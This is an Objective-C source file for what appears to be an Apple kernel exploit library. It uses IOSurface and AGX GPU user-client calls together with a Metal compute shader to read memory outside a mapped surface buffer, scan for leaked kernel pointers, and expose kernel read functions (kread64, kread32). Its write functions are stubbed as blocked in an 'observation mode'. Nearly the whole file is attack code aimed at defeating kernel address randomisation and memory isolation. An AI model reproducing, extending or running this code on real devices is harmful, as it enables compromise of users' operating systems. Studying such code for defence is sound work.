#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <stdarg.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

uint64_t krw_get_kernel_base(void) {
    return gKernelBase;
}

uint64_t krw_get_kernel_slide(void) {
    return gKernelSlide;
}

uint64_t krw_get_agx_va(void) {
    return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa;
}

uint64_t krw_get_agx_span(void) {
    return gAgxSpan;
}

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

static NSString *build_surface_xml(int width,
                                   int height,
                                   int sliceCount,
                                   int bytesPerRow,
                                   int planeSize,
                                   int allocSize,
                                   int bytesPerElement,
                                   uint32_t pixelFormat,
                                   uint32_t cacheMode) {
    NSString *cacheTag = (cacheMode != 0)
        ? [NSString stringWithFormat:@"<key>IOSurfaceCacheMode</key><integer>%u</integer>", cacheMode]
        : @"";

    return [NSString stringWithFormat:
           @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>%d</integer>"
           "<key>IOSurfaceHeight</key><integer>%d</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>%d</integer>"
           "<key>IOSurfacePixelFormat</key><integer>%u</integer>"
           "<key>IOSurfaceAllocSize</key><integer>%d</integer>"
           "<key>IOSurfaceSliceCount</key><integer>%d</integer>"
           "%@"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>%d</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>%d</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>%d</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>%d</integer>"
           "<key>IOSurfacePlaneSize</key><integer>%d</integer>"
           "</dict></array></dict></plist>\n",
           width, height, bytesPerElement, pixelFormat, allocSize, sliceCount,
           cacheTag,
           width, height, bytesPerElement, bytesPerRow, planeSize];
}

static uint32_t create_surface_with_scalar(io_connect_t conn,
                                           NSString *xml,
                                           uint64_t scalar0,
                                           kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = { scalar0 };
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "AGXAcceleratorG14P"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static uint64_t agx_map_with_mode(uint32_t sid,
                                  uint32_t opCode,
                                  uint32_t arg34,
                                  io_connect_t *out_ac,
                                  uint64_t *out_span,
                                  kern_return_t *out_kr) {
    if (out_ac) *out_ac = 0;
    if (out_span) *out_span = 0;
    if (out_kr) *out_kr = KERN_FAILURE;

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return 0;

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_kr) *out_kr = kr;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = opCode;
    *(uint32_t *)(in + 0x34) = arg34;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t ga = *(uint64_t *)(out_buf + 0x00);
    uint64_t sp = *(uint64_t *)(out_buf + 0x28);

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        return 0;
    }

    if (out_ac) *out_ac = ac;
    return ga;
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        observer_log(@"Metal library hatası: %@", err);
        return false;
    }

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64_on_buf(id<MTLBuffer> buf, int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) {
            return 0;
        }

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

static void scan_surface_window(id<MTLBuffer> buf,
                                int64_t startDelta,
                                int64_t endDelta,
                                int64_t step,
                                const char *tag,
                                uint64_t gpuVa,
                                uint32_t maxLoggedNonZero,
                                uint64_t *outKvaCandidate) {
    if (step <= 0 || startDelta >= endDelta) return;

    uint64_t samples = 0;
    uint64_t nonZeroSamples = 0;
    uint32_t loggedNonZero = 0;
    uint64_t firstNonZeroDelta = 0;
    uint64_t firstNonZeroVal = 0;
    uint64_t lastNonZeroDelta = 0;
    uint64_t lastNonZeroVal = 0;

    for (int64_t delta = startDelta; delta < endDelta; delta += step) {
        bool ok = false;
        uint64_t val = raw_gpu_read64_on_buf(buf, delta, &ok);
        if (!ok) {
            observer_log(@"[%s] GPU okuma durdu (delta=0x%llx samples=%llu nonZero=%llu)",
                         tag, delta, samples, nonZeroSamples);
            break;
        }
        samples++;

        uint64_t untagged = val | 0xFFFF000000000000ULL;

        if (val != 0) {
            if (nonZeroSamples == 0) {
                firstNonZeroDelta = (uint64_t)delta;
                firstNonZeroVal = val;
            }
            lastNonZeroDelta = (uint64_t)delta;
            lastNonZeroVal = val;
            nonZeroSamples++;

            if (loggedNonZero < maxLoggedNonZero) {
                loggedNonZero++;
                uint32_t lo32 = (uint32_t)(val & 0xFFFFFFFFULL);
                uint32_t hi32 = (uint32_t)(val >> 32);
                int64_t dBase = (int64_t)val - (int64_t)gpuVa;
                observer_log(@"[%s] NonZero[%u/%llu] delta=0x%llx val=0x%llx lo32=0x%x hi32=0x%x dBase=0x%llx",
                             tag, loggedNonZero, nonZeroSamples,
                             (uint64_t)delta, val, lo32, hi32,
                             (unsigned long long)dBase);
            }
        }

        if (outKvaCandidate && *outKvaCandidate == 0 &&
            (val & 0xFF00000000000000ULL) != 0 &&
            (untagged >= 0xFFFFFFE000000000ULL) &&
            (untagged < 0xFFFFFFFFFFFF0000ULL) &&
            ((untagged & 0x7ULL) == 0)) {
            uint64_t cand = untagged - (uint64_t)delta;
            observer_log(@"[%s] KVA adayı yakalandı! (gpuVa=0x%llx) delta=0x%llx val=0x%llx untagged=0x%llx base=0x%llx",
                         tag, gpuVa, delta, val, untagged, cand);
            *outKvaCandidate = cand;
        }
    }

    if (nonZeroSamples > 0) {
        observer_log(@"[%s] Tarama bitti (0x%llx..0x%llx step=0x%llx); samples=%llu nonZero=%llu logged=%u first=(0x%llx:0x%llx) last=(0x%llx:0x%llx)",
                     tag, (uint64_t)startDelta, (uint64_t)endDelta, (uint64_t)step,
                     samples, nonZeroSamples, loggedNonZero,
                     firstNonZeroDelta, firstNonZeroVal,
                     lastNonZeroDelta, lastNonZeroVal);
    }
}

static void scan_remaining_deltas_on_surface(id<MTLBuffer> buf,
                                             size_t alloc,
                                             const char *label,
                                             uint64_t ga,
                                             uint64_t *outKva) {
    int64_t safeEnd = (int64_t)(alloc & ~0x7ULL);
    if (safeEnd <= 0) return;

    char tag[48];

    /* 0x00000..0x18000 arası daha önce taranmamış yüzeyler */
    snprintf(tag, sizeof(tag), "%s:r_00_10k", label);
    scan_surface_window(buf, 0x00000, (safeEnd < 0x10000) ? safeEnd : 0x10000, 0x80, tag, ga, 16, outKva);

    snprintf(tag, sizeof(tag), "%s:r_10_18k", label);
    if (safeEnd > 0x10000) {
        scan_surface_window(buf, 0x10000, (safeEnd < 0x18000) ? safeEnd : 0x18000, 0x80, tag, ga, 16, outKva);
    }

    /* 0x180c0..0x37fe0 arası ara yüzey */
    snprintf(tag, sizeof(tag), "%s:r_18_38k", label);
    if (safeEnd > 0x180c0) {
        scan_surface_window(buf, 0x180c0, (safeEnd < 0x37fe0) ? safeEnd : 0x37fe0, 0x100, tag, ga, 20, outKva);
    }

    /* 0x38040 sonrası tampon sonuna kadar kalan yüzey */
    snprintf(tag, sizeof(tag), "%s:r_38k_end", label);
    if (safeEnd > 0x38040) {
        scan_surface_window(buf, 0x38040, safeEnd, 0x100, tag, ga, 20, outKva);
    }
}

int krw_init(void) {
    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        observer_log(@"Özel krw_provider aktif; provider->init çağrılıyor.");
        uint64_t kbase = 0;
        uint64_t kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        return KRW_SUCCESS;
    }

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        observer_log(@"IOSurfaceRoot servisi bulunamadı.");
        return KRW_ERR_SERVICE_NOT_FOUND;
    }

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        observer_log(@"IOSurfaceRoot IOServiceOpen başarısız: kr=0x%x", kr);
        return KRW_ERR_OPEN_FAILED;
    }

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface_with_scalar(gConn, normal_xml(), 0, &surfKr);
    observer_log(@"Kontrol yüzey sid=%u kr=0x%x", gCtrlSid, surfKr);
    if (!gCtrlSid) {
        return KRW_ERR_SURFACE_CREATE;
    }

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    if (!gDev || !gQueue || !create_read_pipeline()) {
        observer_log(@"Metal pipeline/device oluşturulamadı.");
        return KRW_ERR_METAL;
    }

    typedef struct {
        const char *label;
        int width;
        int height;
        int slices;
        int bpr;
        int planeSz;
        int allocSz;
        int bpe;
        uint32_t pixFmt;
        uint32_t cacheMode;
        uint64_t createScalar0;
        uint32_t agxOpCode;
        uint32_t agxArg34;
        bool scanAllDeltas;
    } multi_surface_spec_t;

    const multi_surface_spec_t specs[] = {
        { "P0_base",        64,   64, 4,  256,  16384,  0x10000, 4, 1111970369U, 0, 0ULL,  0x82, 0, true  },
        { "P0_wide_128",   128,   64, 4,  512,  32768,  0x20000, 4, 1111970369U, 0, 0ULL,  0x82, 0, true  },
        { "P0_big_1m",     128,  128, 4,  512,  65536, 0x100000, 4, 1111970369U, 0, 0ULL,  0x82, 0, true  },
        { "P0_arg34_1",     64,   64, 4,  256,  16384,  0x10000, 4, 1111970369U, 0, 0ULL,  0x82, 1, false },
        { "P0_cache_1",     64,   64, 4,  256,  16384,  0x10000, 4, 1111970369U, 1, 0ULL,  0x82, 0, false },
        { "P0_sc1_arg34_2", 64,   64, 4,  256,  16384,  0x10000, 4, 1111970369U, 0, 1ULL,  0x82, 2, false },
    };

    uint64_t observedKva = 0;

    for (size_t i = 0; i < sizeof(specs) / sizeof(specs[0]); i++) {
        NSString *xml = build_surface_xml(specs[i].width,
                                          specs[i].height,
                                          specs[i].slices,
                                          specs[i].bpr,
                                          specs[i].planeSz,
                                          specs[i].allocSz,
                                          specs[i].bpe,
                                          specs[i].pixFmt,
                                          specs[i].cacheMode);
        kern_return_t pKr = KERN_SUCCESS;
        uint32_t sid = create_surface_with_scalar(gConn, xml, specs[i].createScalar0, &pKr);
        if (sid == 0) {
            observer_log(@"%s -> sid=0 kr=0x%x (sc0=0x%llx)",
                         specs[i].label, pKr, specs[i].createScalar0);
            continue;
        }

        IOSurfaceRef surf = IOSurfaceLookup(sid);
        if (!surf) {
            observer_log(@"%s sid=%u IOSurfaceLookup başarısız.", specs[i].label, sid);
            continue;
        }

        void *base = IOSurfaceGetBaseAddress(surf);
        size_t alloc = IOSurfaceGetAllocSize(surf);
        if (!base || alloc < 0x10000) {
            observer_log(@"%s sid=%u geçersiz base/alloc (%p / 0x%zx)", specs[i].label, sid, base, alloc);
            CFRelease(surf);
            continue;
        }

        id<MTLBuffer> buf = [gDev newBufferWithBytesNoCopy:base
                                                   length:alloc
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];
        if (!buf) {
            observer_log(@"%s sid=%u MTLBuffer oluşturulamadı.", specs[i].label, sid);
            CFRelease(surf);
            continue;
        }

        io_connect_t ac = 0;
        uint64_t span = 0;
        kern_return_t mapKr = KERN_FAILURE;
        uint64_t ga = agx_map_with_mode(sid,
                                        specs[i].agxOpCode,
                                        specs[i].agxArg34,
                                        &ac,
                                        &span,
                                        &mapKr);
        observer_log(@"%s sid=%u (alloc=0x%zx sc0=0x%llx op=0x%x a34=%u cm=%u) -> ga=0x%llx span=0x%llx mapKr=0x%x",
                     specs[i].label, sid, alloc, specs[i].createScalar0,
                     specs[i].agxOpCode, specs[i].agxArg34, specs[i].cacheMode,
                     ga, span, mapKr);

        if (ga != 0 && ac != 0) {
            char t18[32], t38[32];
            snprintf(t18, sizeof(t18), "%s:win18k", specs[i].label);
            snprintf(t38, sizeof(t38), "%s:win38k", specs[i].label);

            scan_surface_window(buf, 0x18000, 0x180c0, 0x8, t18, ga, 12, &observedKva);
            scan_surface_window(buf, 0x37fe0, 0x38040, 0x8, t38, ga, 12, &observedKva);

            if (specs[i].scanAllDeltas) {
                scan_remaining_deltas_on_surface(buf, alloc, specs[i].label, ga, &observedKva);
            }

            if (gSurf) CFRelease(gSurf);
            if (gAgxConn) IOServiceClose(gAgxConn);
            gSurf = surf;
            gF1Sid = sid;
            gF1Buf = buf;
            gAgxConn = ac;
            gRawGpuVa = ga;
            gAgxSpan = span;
            gAgxVa = ga;

            if (verify_kernel_va_range(observedKva)) {
                gKernelBase = observedKva;
                gAgxVa = observedKva;
                return KRW_SUCCESS;
            }
        } else {
            if (ac) IOServiceClose(ac);
            CFRelease(surf);
        }
    }

    return KRW_ERR_NO_KVA_LEAK;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64_on_buf(gF1Buf, delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
    gKernelBase = 0;
    gKernelSlide = 0;
}
